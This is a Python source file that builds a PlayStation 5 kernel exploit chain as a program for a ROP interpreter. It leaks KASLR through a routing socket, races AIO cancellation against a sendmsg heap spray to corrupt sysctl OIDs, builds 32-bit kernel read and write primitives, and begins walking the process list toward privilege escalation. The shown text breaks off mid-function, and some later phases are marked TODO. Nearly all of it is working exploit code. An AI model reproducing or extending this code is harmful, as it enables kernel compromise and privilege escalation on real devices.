"""Relapse exploit as a SlopROP VM program.

Translates the relapse exploit chain into VM instructions that execute
self-contained on the PS5 through the ROP interpreter.  No host
interaction after the initial blob delivery.

Testable offline:  python -m programs.relapse

Phases:
  1. KASLR leak (socket/write/read on AF_ROUTE)
  2. AIO setup + 3-race chain (arm_a, steer, arm_b)
  3. OID C prep + kread32/kwrite32 + allproc walk    [needs MIBs]
  4. Privilege escalation                             [TODO]
  5. JIT SHM + shellcode pivot                        [TODO]
"""

from vm.program import Program

# ═══════════════════════════════════════════════════════════════════
# Register allocation
# ═══════════════════════════════════════════════════════════════════
# r0-r9:    constants (function addresses, magic numbers)
# r10-r29:  general-purpose / scratch
# r30-r49:  kernel addresses (computed from kbase)
# r50-r79:  relapse state (AIO ids, fds, OID values)
# r80-r99:  priv-esc state (proc, ucred, fd_ptr)
# r100-r119: free
# r120-r126: data pointers (rtm buffer, reply buffer, strings)
# r127:     discard sink

# ── r0 is the zero register (always 0, used as default for unused CALL args) ──

# ── Function registers (pre-loaded with LK+offset) ──
R_WRITE      = 1
R_READ       = 2
R_CLOSE      = 3
R_GETPID     = 4
R_SOCKET     = 5
R_PIPE2      = 6
R_SOCKETPAIR = 7
R_USLEEP     = 8
R_MEMCPY     = 9

# ── More function registers ──
R_SYSCTLBYNAME = 11
R_SYSCTL = 72       # __sysctl (thin wrapper, 4-arg for reads)
R_IOCTL  = 79       # ioctl (via libSceNet PLT)
R_AIO_SUBMIT   = 24   # aio_submit_read (4-arg: req, count, prio, id_out)
R_AIO_WAIT     = 25   # aio_multi_wait
R_AIO_POLL     = 26   # aio_multi_poll
R_AIO_CANCEL   = 27   # aio_multi_cancel

# ── Constant registers ──
R_ZERO       = 0
R_AF_ROUTE   = 12
R_SOCK_RAW   = 13
R_FOUR       = 14   # sizeof(int), for sysctl newlen
R_INSN_SIZE  = 15   # 64, for branch arithmetic
R_ONE        = 10
R_AF_UNIX    = 28   # AF_UNIX = 1
R_SOCK_STREAM = 29  # SOCK_STREAM = 1

# ── KASLR phase ──
R_ROUTE_FD   = 16
R_RTM_BUF    = 17   # pointer to RTM_GET message in data section
R_RTM_LEN    = 18   # 0x1EF
R_REPLY_BUF  = 19   # pointer to reply buffer in data section
R_REPLY_SIZE = 20
R_LEAKED_PTR = 21   # raw leaked kernel address
R_KASLR_OFF  = 22   # known offset to subtract
R_KBASE      = 23   # computed kernel base

# ── Kernel address registers (computed: kbase + offset) ──
R_ALLPROC    = 30
R_OID_A_KIND = 31
R_OID_A_ARG1 = 32
R_OID_B_KIND = 33
R_OID_B_ARG1 = 34
R_OID_C_KIND = 35
R_OID_C_ARG1 = 36

# ── Allproc walk ──
R_OUR_PID    = 40
R_CUR_PROC   = 41
R_CUR_PID    = 42
R_ADDR_TMP   = 43
R_PID_OFF    = 44   # PROC_P_PID = 0xBC
R_NEXT_OFF   = 45   # p_list.le_next = 0x10
R_UCRED_OFF  = 46   # PROC_P_UCRED = 0x40
R_FD_OFF     = 47   # PROC_P_FD = 0x48
R_FOUND      = 48

# ── AIO phase ──
R_PAIR_BUF   = 50   # data section: socketpair fd output (8 bytes per pair)
R_REQ_BUF    = 51   # data section: AIO request struct (0x28 bytes)
R_SINK_BUF   = 52   # data section: AIO read sink (1 byte)
R_IDS_BUF    = 53   # data section: AIO id output array
R_STATES_BUF = 54   # data section: AIO poll states array
R_PARK_FD    = 55   # fd from park socketpair (read end)
R_AIO_COUNT  = 56   # loop counter
R_AIO_MAX    = 57   # total waiters needed
R_AIO_OFF    = 58   # current offset into ids/pairs arrays
R_AIO_EIGHT  = 59   # constant 8 (stride for pair array)
R_SYSCTL_BUF = 61   # data section: sysctl read/write buffer
R_SYSCTL_NAME = 65  # data section: sysctl name "kern.smp.cpus" (OID A pointer)
R_SYSCTL_LENP = 66  # data section: sysctl output length
R_SYSCTL_VAL  = 67  # data section: sysctl write value (4 bytes)
R_SYSCTL_NAME_B = 112  # data section: "kern.smp.maxcpus" (OID B read/write)
R_TIMEOUT_BUF = 68  # data section: aio_multi_wait timeout
R_TEST_VAL    = 69  # constant 0x41414141
R_ATTEMPT     = 70  # race retry counter
R_MAX_ATTEMPT = 71  # max retries

# ── Race phase ──
R_SYSCTL_MIB   = 73   # data section: MIB buffer (name2oid input + result)
R_RACE_NODES   = 74   # data section: AIO request nodes for race
R_RACE_GIDS    = 75   # data section: group IDs for multi_wait
R_SPRAY_IDS    = 76   # data section: AIO spray IDs
R_RACE_I       = 77   # race loop counter
R_N_WAITERS    = 78   # total waiter group count
R_CHURN_REQ    = 100  # ioctl churn request value
R_NEG_ONE      = 101  # 0xFFFFFFFF (-1 as 32-bit)
R_SYS_IOCTL    = 111  # syscall number 54
R_SYS_SENDMSG  = 113  # syscall number 28
R_N_REQS       = 102  # number of AIO requests per spray
R_NODE_MUTEX   = 103  # kaddr of node_mutex
R_TARGET1      = 104  # kaddr of oid_a.deadSink
R_TARGET2      = 105  # kaddr of oid_a.kindByte3
R_CHURN_I      = 106  # churn loop counter
R_CHURN_MAX    = 107  # churn loop limit
R_SPRAY_I      = 108  # spray loop counter
R_SPRAY_MAX    = 109  # spray loop limit
R_REQ_SIZE     = 110  # AIO_REQ_SIZE = 0x28
R_SPRAY_FD     = 114  # (reserved)
R_IOV_BUF      = 115  # data section: iov array for sendmsg
R_MSGHDR_BUF   = 116  # data section: msghdr struct for sendmsg
R_SYSCTL_MIB_C = 117  # data section: OID C MIB [9, 8]
R_KADDR_HIGH   = 118  # constant 0xFFFFFFFF00000000 (kernel VA high bits)
R_LOG_BUF      = 119  # data section: log buffer start (fixed)
R_LOG_PTR      = 60   # log write pointer (advances with each _emit_log)
R_SYS_SYSCTL   = 123  # constant 0xCA (SYS___sysctl) — used by set_window_high

# ── Priv-esc ──
R_UCRED_ADDR = 80
R_FD_ADDR    = 81

# ── TCP communication (for host write-back) ──
R_CONN_FD_ADDR = 62   # address where conn_fd is stored
R_CONN_FD    = 63      # the fd value itself
R_DATA_BASE  = 64      # data section base (patched after build)

# ── Pointers into data section ──
R_RET_SLOT_PTR = 120  # &reply_buf[RET_SLOT * 8] for KASLR extract

# ── Sink ──
R_DISCARD    = 127

# ── Struct offsets ──
PROC_P_PID = 0xBC
PROC_P_UCRED = 0x40
PROC_P_FD = 0x48
PROC_P_LIST_NEXT = 0x10

# RTM constants
RTM_MSG_LEN = 0x1EF
REPLY_BUF_SIZE = 0x800
RET_SLOT = 0x180  # byte offset from reply start to the leaked kptr (rtmsg2_ret)


def vm_print(p, text):
    """Write text to the log buffer.  ~3 instructions per 8 chars."""
    data = text.encode('ascii') if isinstance(text, str) else text
    for i in range(0, len(data), 8):
        chunk = data[i:i + 8].ljust(8, b'\x00')
        p.set(R_ADDR_TMP, int.from_bytes(chunk, 'little'))
        p.store(R_LOG_PTR, R_ADDR_TMP)
        p.add(R_LOG_PTR, R_LOG_PTR, R_AIO_EIGHT)


def vm_print_hex(p, val_reg):
    """Write \\xff + 8-byte value to the log buffer.  Host formats as hex."""
    p.set(R_ADDR_TMP, 0xFF)  # marker byte
    p.store(R_LOG_PTR, R_ADDR_TMP)
    p.add(R_LOG_PTR, R_LOG_PTR, R_AIO_EIGHT)
    p.store(R_LOG_PTR, val_reg)
    p.add(R_LOG_PTR, R_LOG_PTR, R_AIO_EIGHT)


def vm_flush(p):
    """Send the log buffer to the host and reset the write pointer."""
    p.sub(R_ADDR_TMP, R_LOG_PTR, R_LOG_BUF)
    p.set(R_FOUND, 4)  # SYS_WRITE
    p.syscall(R_FOUND, [R_CONN_FD, R_LOG_BUF, R_ADDR_TMP], dst_reg=R_DISCARD)
    p.add(R_LOG_PTR, R_LOG_BUF, R_ZERO)


def build_exploit_program(fw_offsets, relapse_offsets=None):
    """Build the full exploit as a VM Program.

    Args:
        fw_offsets: dict with 'allproc', 'rtmsg2_ret', etc. (from KERNEL table)
        relapse_offsets: dict with OID addresses (from relapse_offsets.py)

    Returns:
        (Program, data_section_requests) where data_section_requests is a list
        of (name, size) tuples that the emitter must allocate in the data section.
    """
    p = Program()
    data_reqs = []  # (name, size) — caller allocates and sets register pointers

    # ── Phase 1: KASLR leak ──
    _emit_kaslr_leak(p, fw_offsets)

    # Init log + conn_fd
    p.load(R_CONN_FD, R_CONN_FD_ADDR)
    vm_print(p, 'kbase = ')
    vm_print_hex(p, R_KBASE)
    vm_print(p, '\n')
    vm_flush(p)

    # ── Phase 2: AIO park + race chain ──
    n_workers = 2
    n_waiters = 10  # 10 waiters → 1024B zone (proven for SceShellCore)
    n_batches = 3   # arm_a + steer + arm_b

    _emit_park_workers(p, n_workers=n_workers)
    vm_print(p, 'park workers done\n')

    if relapse_offsets:
        _emit_full_race_chain(p, fw_offsets, relapse_offsets,
                              n_workers, n_waiters)


    # TODO: Phase 5 — JIT + shellcode

    max_aio = n_workers + n_waiters * n_batches + 4
    total_pairs = n_waiters * n_batches
    data_reqs = [
        ('rtm_buf', RTM_MSG_LEN),
        ('reply_buf', REPLY_BUF_SIZE),
        ('pair_buf', total_pairs * 8),
        ('req_buf', 0x28),
        ('sink_buf', 8),
        ('ids_buf', max_aio * 4),
        ('states_buf', max_aio * 4),
        ('sysctl_mib', 32),          # general MIB [1,1] (kern.ostype) for testing
        ('sysctl_name', 32),         # "kern.smp.cpus\0" (OID A name string)
        ('sysctl_name_b', 32),       # "kern.smp.maxcpus\0" (OID B name string)
        ('sysctl_lenp', 8),          # output length
        ('sysctl_buf', 16),          # read original + readback
        ('sysctl_val', 8),           # write value
        ('timeout_buf', 16),         # timespec for aio_multi_wait
        ('race_nodes', 13 * 0x28),   # AIO request nodes for churn
        ('iov_buf', (n_waiters * 0x38 + 15) & ~15),  # sendmsg iov: match waiter zone
        ('msghdr_buf', 48),          # sendmsg msghdr
        ('sysctl_mib_c', 8),         # OID C MIB [9, 8] for set_window_high
        ('log_buf', 4096),           # buffered log output (flushed over TCP)
    ]
    return p, data_reqs


def _emit_kaslr_leak(p, fw_offsets):
    """Phase 1: KASLR leak via AF_ROUTE socket."""

    # socket(AF_ROUTE, SOCK_RAW, 0)
    p.call(R_SOCKET, [R_AF_ROUTE, R_SOCK_RAW, R_ZERO], dst_reg=R_ROUTE_FD)

    # write(route_fd, rtm_buf, 0x1EF)
    p.call(R_WRITE, [R_ROUTE_FD, R_RTM_BUF, R_RTM_LEN], dst_reg=R_DISCARD)

    # read(route_fd, reply_buf, 0x800)
    p.call(R_READ, [R_ROUTE_FD, R_REPLY_BUF, R_REPLY_SIZE], dst_reg=R_DISCARD)

    # close(route_fd)
    p.call(R_CLOSE, [R_ROUTE_FD], dst_reg=R_DISCARD)

    # Extract kbase
    p.load(R_LEAKED_PTR, R_RET_SLOT_PTR)
    p.sub(R_KBASE, R_LEAKED_PTR, R_KASLR_OFF)

    # Compute kernel addresses from kbase
    p.set(R_ADDR_TMP, fw_offsets['allproc'])
    p.add(R_ALLPROC, R_KBASE, R_ADDR_TMP)


def _emit_aio_request(p, req_base, fd_reg, sink_reg):
    """Build one AIO request struct at [req_base].

    AIO request layout (0x28 bytes):
      +0x00: offset (u64) = 0
      +0x08: nbyte (u64) = 1
      +0x10: buf (u64) = sink_buf
      +0x18: result (u64) = 0
      +0x20: fd (i32) = socket fd
    """
    p.store(req_base, R_ZERO)             # +0x00: offset = 0
    p.set(R_ADDR_TMP, 8)
    p.add(R_ADDR_TMP, req_base, R_ADDR_TMP)
    p.store(R_ADDR_TMP, R_ONE)            # +0x08: nbyte = 1
    p.set(R_ADDR_TMP, 0x10)
    p.add(R_ADDR_TMP, req_base, R_ADDR_TMP)
    p.store(R_ADDR_TMP, sink_reg)         # +0x10: buf = sink
    p.set(R_ADDR_TMP, 0x18)
    p.add(R_ADDR_TMP, req_base, R_ADDR_TMP)
    p.store(R_ADDR_TMP, R_ZERO)           # +0x18: result = 0
    p.set(R_ADDR_TMP, 0x20)
    p.add(R_ADDR_TMP, req_base, R_ADDR_TMP)
    p.store(R_ADDR_TMP, fd_reg)           # +0x20: fd


def _emit_park_workers(p, n_workers=2):
    """Park AIO worker threads by submitting blocking reads.

    Creates one socketpair, then submits n_workers AIO reads on
    the read end. Each AIO read blocks a worker thread.
    """
    # socketpair(AF_UNIX, SOCK_STREAM, 0, pair_buf)
    p.call(R_SOCKETPAIR, [R_AF_UNIX, R_SOCK_STREAM, R_ZERO, R_PAIR_BUF],
           dst_reg=R_DISCARD)

    # Read the read-end fd from pair_buf[0]
    p.load(R_PARK_FD, R_PAIR_BUF)

    # Submit n_workers AIO reads via VM loop
    # R_AIO_COUNT tracks ids_buf offset (by 4s)
    p.set(R_AIO_MAX, n_workers * 4)

    p.label('park_loop')
    _emit_aio_request(p, R_REQ_BUF, R_PARK_FD, R_SINK_BUF)
    p.add(R_FOUND, R_IDS_BUF, R_AIO_COUNT)
    p.set(R_ADDR_TMP, 3)
    p.call(R_AIO_SUBMIT, [R_REQ_BUF, R_ONE, R_ADDR_TMP, R_FOUND],
           dst_reg=R_DISCARD)
    p.add(R_AIO_COUNT, R_AIO_COUNT, R_FOUR)
    p.blt(R_AIO_COUNT, R_AIO_MAX, 'park_loop')


_setup_waiter_seq = 0


def _emit_setup_waiters(p, n_waiters):
    """Create socketpairs and submit AIO reads in a VM loop.

    Each iteration:
      1. socketpair(AF_UNIX, SOCK_STREAM, 0, &pair_buf[off])
      2. Load read-end fd
      3. Build AIO request
      4. aio_submit_read
    """
    global _setup_waiter_seq
    tag = f'setup_{_setup_waiter_seq}'
    _setup_waiter_seq += 1

    p.set(R_ADDR_TMP, n_waiters * 4)
    p.add(R_AIO_MAX, R_AIO_COUNT, R_ADDR_TMP)

    p.label(tag)

    p.add(R_ADDR_TMP, R_PAIR_BUF, R_AIO_OFF)

    p.call(R_SOCKETPAIR, [R_AF_UNIX, R_SOCK_STREAM, R_ZERO, R_ADDR_TMP],
           dst_reg=R_DISCARD)

    p.add(R_ADDR_TMP, R_PAIR_BUF, R_AIO_OFF)
    p.load(R_PARK_FD, R_ADDR_TMP)

    _emit_aio_request(p, R_REQ_BUF, R_PARK_FD, R_SINK_BUF)

    p.add(R_FOUND, R_IDS_BUF, R_AIO_COUNT)
    p.set(R_ADDR_TMP, 3)
    p.call(R_AIO_SUBMIT, [R_REQ_BUF, R_ONE, R_ADDR_TMP, R_FOUND],
           dst_reg=R_DISCARD)

    p.add(R_AIO_COUNT, R_AIO_COUNT, R_FOUR)
    p.add(R_AIO_OFF, R_AIO_OFF, R_AIO_EIGHT)
    p.blt(R_AIO_COUNT, R_AIO_MAX, tag)


def _emit_race_init(p, _ro, n_reqs=10):
    """One-time race setup: template nodes, msghdr, iov base layout.

    n_reqs must match n_waiters so the sendmsg iov allocation lands
    in the same UMA zone as the freed waiter array.
    """
    # Build AIO template nodes for churn (all zeros + fd=-1 at +0x20)
    p.store(R_RACE_NODES, R_ZERO)
    p.set(R_ADDR_TMP, 8)
    p.add(R_ADDR_TMP, R_RACE_NODES, R_ADDR_TMP)
    p.store(R_ADDR_TMP, R_ZERO)
    p.set(R_ADDR_TMP, 0x10)
    p.add(R_ADDR_TMP, R_RACE_NODES, R_ADDR_TMP)
    p.store(R_ADDR_TMP, R_ZERO)
    p.set(R_ADDR_TMP, 0x18)
    p.add(R_ADDR_TMP, R_RACE_NODES, R_ADDR_TMP)
    p.store(R_ADDR_TMP, R_ZERO)
    p.set(R_ADDR_TMP, 0x20)
    p.add(R_ADDR_TMP, R_RACE_NODES, R_ADDR_TMP)
    p.store(R_ADDR_TMP, R_NEG_ONE)

    # Memcpy template to nodes 1..n_reqs-1
    p.set(R_RACE_I, 0x28)
    p.set(R_ADDR_TMP, n_reqs * 0x28)
    p.label('race_tmpl_loop')
    p.add(R_CHURN_I, R_RACE_NODES, R_RACE_I)
    p.callcs(R_MEMCPY, [R_CHURN_I, R_RACE_NODES, R_REQ_SIZE], dst_reg=R_DISCARD)
    p.add(R_RACE_I, R_RACE_I, R_REQ_SIZE)
    p.set(R_ADDR_TMP, n_reqs * 0x28)
    p.blt(R_RACE_I, R_ADDR_TMP, 'race_tmpl_loop')

    # Build iov base: [0, 0, mutex_kaddr, 0]  (target at +0x00 set per race)
    p.store(R_IOV_BUF, R_ZERO)
    p.set(R_ADDR_TMP, 8)
    p.add(R_ADDR_TMP, R_IOV_BUF, R_ADDR_TMP)
    p.store(R_ADDR_TMP, R_ZERO)
    p.set(R_ADDR_TMP, 0x10)
    p.add(R_ADDR_TMP, R_IOV_BUF, R_ADDR_TMP)
    p.store(R_ADDR_TMP, R_NODE_MUTEX)
    p.set(R_ADDR_TMP, 0x18)
    p.add(R_ADDR_TMP, R_IOV_BUF, R_ADDR_TMP)
    p.store(R_ADDR_TMP, R_ZERO)

    # Build msghdr (constant across all races)
    waiter_size = n_reqs * 0x38
    iov_size = (waiter_size + 15) & ~15
    iov_count = iov_size // 16

    p.store(R_MSGHDR_BUF, R_ZERO)                    # msg_name = NULL
    p.set(R_ADDR_TMP, 8)
    p.add(R_ADDR_TMP, R_MSGHDR_BUF, R_ADDR_TMP)
    p.store(R_ADDR_TMP, R_ZERO)                       # msg_namelen = 0
    p.set(R_ADDR_TMP, 0x10)
    p.add(R_ADDR_TMP, R_MSGHDR_BUF, R_ADDR_TMP)
    p.store(R_ADDR_TMP, R_IOV_BUF)                    # msg_iov = iov_buf
    p.set(R_ADDR_TMP, 0x18)
    p.add(R_ADDR_TMP, R_MSGHDR_BUF, R_ADDR_TMP)
    p.set(R_CHURN_I, iov_count)
    p.store(R_ADDR_TMP, R_CHURN_I)                    # msg_iovlen = iov_count
    p.set(R_ADDR_TMP, 0x20)
    p.add(R_ADDR_TMP, R_MSGHDR_BUF, R_ADDR_TMP)
    p.store(R_ADDR_TMP, R_ZERO)                       # msg_control = NULL
    p.set(R_ADDR_TMP, 0x28)
    p.add(R_ADDR_TMP, R_MSGHDR_BUF, R_ADDR_TMP)
    p.store(R_ADDR_TMP, R_ZERO)                       # msg_controllen = 0


def _emit_update_spray_target(p, target_reg):
    """Update spray data for a new race target.

    Sets iov_buf[0x00] = target_kaddr for the sendmsg spray, and
    race_nodes[0x00..0x08] for the ioctl churn.
    """
    p.store(R_IOV_BUF, target_reg)
    p.store(R_RACE_NODES, target_reg)
    p.set(R_ADDR_TMP, 8)
    p.add(R_ADDR_TMP, R_RACE_NODES, R_ADDR_TMP)
    p.store(R_ADDR_TMP, target_reg)
    p.set(R_ADDR_TMP, 0x10)
    p.add(R_ADDR_TMP, R_RACE_NODES, R_ADDR_TMP)
    p.store(R_ADDR_TMP, R_NODE_MUTEX)


def _emit_cancel_steer(p, cancel_idx_reg, _ro):
    """Cancel one group for the steer race.

    The steer decrement shifts OID A's arg1 to point at OID B's arg1.
    Verifies via sysctlbyname write test (CALLCS works post-multi_wait).
    """
    p.add(R_ADDR_TMP, R_RACE_GIDS, cancel_idx_reg)
    p.load(R_ADDR_TMP, R_ADDR_TMP)
    p.store(R_SYSCTL_VAL, R_ADDR_TMP)
    p.set(R_ADDR_TMP, 0x29A)  # SYS_aio_multi_cancel
    p.syscall(R_ADDR_TMP, [R_SYSCTL_VAL, R_ONE, R_SYSCTL_BUF],
              dst_reg=R_DISCARD)
    vm_print(p, 'steer: cancel done\n')

    # Verify steer: write test via sysctlbyname on OID A
    p.set(R_ADDR_TMP, 0x41414141)
    p.store(R_SYSCTL_VAL, R_ADDR_TMP)
    p.callcs(R_SYSCTLBYNAME,
             [R_SYSCTL_NAME, R_ZERO, R_ZERO, R_SYSCTL_VAL, R_FOUR],
             dst_reg=R_FOUND)


def _emit_race_fire(p, tag=''):
    """Fire the AIO race: churn → wait → sendmsg spray → poll.

    Uses sendmsg(fd=0) spray to reclaim the freed waiter array.
    fd=0 is EBADF in SceShellCore — kernel allocs iov data (copyiniov),
    fills with our controlled layout, then frees on EBADF.  The freed
    chunks retain our data for the subsequent cancel to read via UAF.
    """
    pre = f'{tag}_' if tag else ''

    # aio_multi_wait via SYSCALL5 (CALLCS breaks after first multi_wait)
    p.set(R_ADDR_TMP, 0x297)  # SYS_aio_multi_wait
    p.syscall5(R_ADDR_TMP, [R_RACE_GIDS, R_N_WAITERS, R_STATES_BUF, R_ZERO,
                             R_TIMEOUT_BUF], dst_reg=R_DISCARD)

    # Sendmsg spray (256) — immediately after wait, no delay
    p.set(R_SPRAY_I, 0)
    p.set(R_SPRAY_MAX, 256)
    p.label(f'{pre}sendmsg_spray')
    p.syscall(R_SYS_SENDMSG, [R_ZERO, R_MSGHDR_BUF, R_ZERO],
              dst_reg=R_DISCARD)
    p.add(R_SPRAY_I, R_SPRAY_I, R_ONE)
    p.blt(R_SPRAY_I, R_SPRAY_MAX, f'{pre}sendmsg_spray')


def _emit_cancel_and_test(p, cancel_idx_reg, name_reg=None):
    """Cancel one AIO group and verify sysctl write works.

    Sequence matches old relapse: cancel → sysctlbyname write(0x41414141) →
    sysctlbyname readback. R_FOUND = 0 on success (write + readback worked).
    """
    if name_reg is None:
        name_reg = R_SYSCTL_NAME

    p.add(R_ADDR_TMP, R_RACE_GIDS, cancel_idx_reg)
    p.load(R_ADDR_TMP, R_ADDR_TMP)
    p.store(R_SYSCTL_VAL, R_ADDR_TMP)

    p.set(R_ADDR_TMP, 0x29A)  # SYS_aio_multi_cancel
    p.syscall(R_ADDR_TMP, [R_SYSCTL_VAL, R_ONE, R_SYSCTL_BUF],
              dst_reg=R_DISCARD)

    # Write test: write 0x41414141, read back, compare
    p.set(R_ADDR_TMP, 0x41414141)
    p.store(R_SYSCTL_VAL, R_ADDR_TMP)
    p.callcs(R_SYSCTLBYNAME,
             [name_reg, R_ZERO, R_ZERO, R_SYSCTL_VAL, R_FOUR],
             dst_reg=R_ADDR_TMP)
    vm_print(p, 'w:')
    vm_print_hex(p, R_ADDR_TMP)

    # Read back
    p.store(R_SYSCTL_BUF, R_ZERO)
    p.store(R_SYSCTL_LENP, R_FOUR)
    p.callcs(R_SYSCTLBYNAME,
             [name_reg, R_SYSCTL_BUF, R_SYSCTL_LENP, R_ZERO, R_ZERO],
             dst_reg=R_ADDR_TMP)
    p.load(R_FOUND, R_SYSCTL_BUF)
    vm_print(p, ' r:')
    vm_print_hex(p, R_FOUND)
    vm_print(p, '\n')
    vm_flush(p)

    # Compare: R_FOUND = 0 if readback == 0x41414141
    p.set(R_TEST_VAL, 0x41414141)
    p.sub(R_FOUND, R_FOUND, R_TEST_VAL)


def _emit_resolve_mibs(p):
    """Resolve kern.smp.cpus and kern.smp.maxcpus MIBs via sysctlbyname.

    Uses CALLCS to call sysctlbyname on the worker thread pre-multi_wait.
    sysctlbyname internally resolves the name to a numeric MIB via name2oid,
    handling the 6-arg __sysctl call that we can't do directly (no pop_r9).

    Currently reads the values to prove the names resolve. The numeric MIBs
    are still needed for post-race raw __sysctl calls (sysctlbyname deadlocks
    after multi_wait due to a kernel sysctl tree mutex).
    """
    # sysctlbyname("kern.smp.maxcpus", &buf, &len, NULL, 0) — test first
    p.set(R_ADDR_TMP, 4)
    p.store(R_SYSCTL_LENP, R_ADDR_TMP)
    p.callcs(R_SYSCTLBYNAME,
             [R_SYSCTL_NAME_B, R_SYSCTL_BUF, R_SYSCTL_LENP, R_ZERO, R_ZERO],
             dst_reg=R_FOUND)
    vm_print(p, 'sbn maxcpus: ')
    vm_print_hex(p, R_FOUND)

    # sysctlbyname("kern.smp.cpus", &buf, &len, NULL, 0)
    p.set(R_ADDR_TMP, 4)
    p.store(R_SYSCTL_LENP, R_ADDR_TMP)
    p.callcs(R_SYSCTLBYNAME,
             [R_SYSCTL_NAME, R_SYSCTL_BUF, R_SYSCTL_LENP, R_ZERO, R_ZERO],
             dst_reg=R_FOUND)
    vm_print(p, ' cpus: ')
    vm_print_hex(p, R_FOUND)
    vm_print(p, '\n')
    vm_flush(p)


def _emit_race_with_retry(p, ro, tag, target_rva, name_reg, n_waiters,
                          max_retries=5, is_steer=False):
    """One race with retry loop. Each attempt cancels groups 1..N-1.

    Matches the old relapse pattern: multi_wait → spray → cancel each
    group → write test after each cancel. Multiple cancel opportunities
    per attempt dramatically improves the win rate.
    """
    p.set(R_ATTEMPT, 0)
    p.set(R_MAX_ATTEMPT, max_retries)

    p.label(f'{tag}_retry')

    p.add(R_RACE_GIDS, R_IDS_BUF, R_AIO_COUNT)
    _emit_setup_waiters(p, n_waiters)
    p.set(R_N_WAITERS, n_waiters)

    p.set(R_ADDR_TMP, target_rva)
    p.add(R_TARGET2, R_KBASE, R_ADDR_TMP)
    _emit_update_spray_target(p, R_TARGET2)

    _emit_race_fire(p, tag=tag)

    # Cancel group 1 + test (each retry gets a fresh multi_wait + spray)
    if is_steer:
        _emit_cancel_steer(p, R_FOUR, ro)
    else:
        _emit_cancel_and_test(p, R_FOUR, name_reg)

    # All cancels failed this attempt — retry
    p.add(R_ATTEMPT, R_ATTEMPT, R_ONE)
    p.blt(R_ATTEMPT, R_MAX_ATTEMPT, f'{tag}_retry')

    vm_print(p, f'{tag}: FAIL\n')
    vm_flush(p)
    p.halt()

    p.label(f'{tag}_ok')
    vm_print(p, f'{tag}: ok\n')
    vm_flush(p)


def _emit_full_race_chain(p, fw_offsets, ro, _n_workers, n_waiters):
    """Full race chain: arm A → steer → arm B → Phase 3.

    Three race sequences with fresh waiter batches, followed by
    OID C prep and allproc walk via kernel R/W.
    """
    n_reqs = n_waiters  # must match so spray hits same UMA zone as waiter

    # ── Race constants ──
    p.set(R_N_REQS, n_reqs)
    p.set(R_REQ_SIZE, 0x28)
    p.set(R_NEG_ONE, 0xFFFFFFFF)
    p.set(R_SYS_IOCTL, 54)
    churn_size = n_reqs * 0x38
    churn_req = (0x80000000 | (churn_size << 16) | 0x4101) & 0xFFFFFFFF
    p.set(R_CHURN_REQ, churn_req)
    p.set(R_ADDR_TMP, ro['node_mutex'])
    p.add(R_NODE_MUTEX, R_KBASE, R_ADDR_TMP)

    _emit_resolve_mibs(p)

    # Restore sysctl_mib to [1,1] (kern.ostype) for cancel sanity tests
    p.set(R_ADDR_TMP, 1)
    p.store(R_SYSCTL_MIB, R_ADDR_TMP)
    p.add(R_FOUND, R_SYSCTL_MIB, R_AIO_EIGHT)
    p.store(R_FOUND, R_ADDR_TMP)

    _emit_race_init(p, ro, n_reqs)

    # ═══════ ARM OID A (kern.smp.cpus writable) ═══════
    _emit_race_with_retry(p, ro, 'arm_a',
                          ro['oid_a']['kindByte3'], R_SYSCTL_NAME,
                          n_waiters, max_retries=3)

    # ═══════ STEER OID A → writes target OID B's arg1 ═══════
    _emit_race_with_retry(p, ro, 'steer',
                          ro['oid_a']['arg1Byte1'], R_SYSCTL_NAME,
                          n_waiters, max_retries=3, is_steer=True)

    # ═══════ ARM OID B (kern.smp.maxcpus writable) ═══════
    _emit_race_with_retry(p, ro, 'arm_b',
                          ro['oid_b']['kindByte3'], R_SYSCTL_NAME_B,
                          n_waiters, max_retries=3)

    # ═══════ Phase 3: OID C + kernel R/W + allproc walk ═══════
    vm_print(p, 'phase 3 start\n')
    _emit_phase3(p, fw_offsets, ro)
    vm_print(p, 'phase 3 done\n')


def _emit_phase3(p, _fw_offsets, ro):
    """Phase 3: Prepare OID C, set window, allproc walk via kread32.

    Prerequisites: OID A and B are armed (writable), OID A steered
    to write to OID B's arg1.  R_ALLPROC set from KASLR phase.

    1. Make OID C writable + point it at OID B's arg1+4 (high dword)
    2. Set window high = 0xFFFFFFFF (kernel VA space)
    3. Walk allproc to find SceShellCore by PID
    4. Read ucred and fd pointers for privilege escalation
    """
    # ── Prepare OID C via kwrite32 (uses OID A+B, already armed) ──
    oid_c_kind = ro['oid_c']['kind']
    oid_c_arg1 = ro['oid_c']['arg1']
    oid_b_arg1_hi = ro['oid_b']['arg1'] + 4

    # kwrite32(kbase + oid_c_kind, writable_kind)
    p.set(R_ADDR_TMP, oid_c_kind)
    p.add(R_ADDR_TMP, R_KBASE, R_ADDR_TMP)
    p.set(R_FOUND, ro['oid_writable_kind'])
    _emit_kwrite32(p, R_ADDR_TMP, R_FOUND)
    vm_print(p, 'kwrite32 #1 done\n')

    # kwrite32(kbase + oid_c_arg1, oid_b_arg1_hi & 0xFFFFFFFF)
    p.set(R_ADDR_TMP, oid_c_arg1)
    p.add(R_ADDR_TMP, R_KBASE, R_ADDR_TMP)
    p.set(R_FOUND, oid_b_arg1_hi & 0xFFFFFFFF)
    _emit_kwrite32(p, R_ADDR_TMP, R_FOUND)
    vm_print(p, 'kwrite32 #2 done\n')

    # kwrite32(kbase + oid_c_arg1 + 4, oid_b_arg1_hi >> 32)
    p.set(R_ADDR_TMP, oid_c_arg1 + 4)
    p.add(R_ADDR_TMP, R_KBASE, R_ADDR_TMP)
    p.set(R_FOUND, (oid_b_arg1_hi >> 32) & 0xFFFFFFFF)
    _emit_kwrite32(p, R_ADDR_TMP, R_FOUND)
    vm_print(p, 'kwrite32 #3 done\n')

    # ── Set window high to 0xFFFFFFFF (kernel space) ──
    p.set(R_FOUND, 0xFFFFFFFF)
    _emit_set_window_high(p, R_FOUND)
    vm_print(p, 'window high set\n')

    vm_flush(p)

    # ── Read allproc head (low 32 bits) ──
    _emit_kread32(p, R_ALLPROC, R_CUR_PROC)
    vm_print(p, 'allproc head: ')
    vm_print_hex(p, R_CUR_PROC)
    vm_print(p, '\n')
    # Reconstruct full 64-bit pointer: 0xFFFFFFFF_00000000 + low32
    p.beq(R_CUR_PROC, R_ZERO, 'proc_not_found')
    p.add(R_CUR_PROC, R_CUR_PROC, R_KADDR_HIGH)

    # ── getpid ──
    p.call(R_GETPID, [], dst_reg=R_OUR_PID)

    # ── Allproc walk via kread32 ──
    p.set(R_ATTEMPT, 0)
    p.set(R_MAX_ATTEMPT, 200)

    p.label('proc_walk')
    p.add(R_ADDR_TMP, R_CUR_PROC, R_PID_OFF)
